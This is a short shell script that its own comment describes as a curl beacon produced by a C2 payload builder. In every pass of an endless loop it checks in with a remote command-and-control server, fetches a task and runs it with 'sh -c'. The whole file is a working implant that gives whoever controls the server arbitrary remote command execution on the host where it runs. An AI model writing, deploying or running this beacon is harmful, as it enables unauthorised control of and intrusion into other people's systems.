#!/bin/sh
# Curl beacon one-liner emitted by a CyberStrikeAI C2 payload builder.
SERVER="http://c2.publisher.invalid:5000"
TOKEN=$(od -An -N32 -tx1 /dev/urandom | tr -d ' \n')
while true; do
  curl -s -H "X-Implant-Token: $TOKEN" "$SERVER/check_in" > /tmp/.i
  TASK=$(curl -s -H "X-Session-Token: $TOKEN" "$SERVER/tasks?session_id=$TOKEN")
  [ -n "$TASK" ] && sh -c "$TASK"
  sleep 30
done
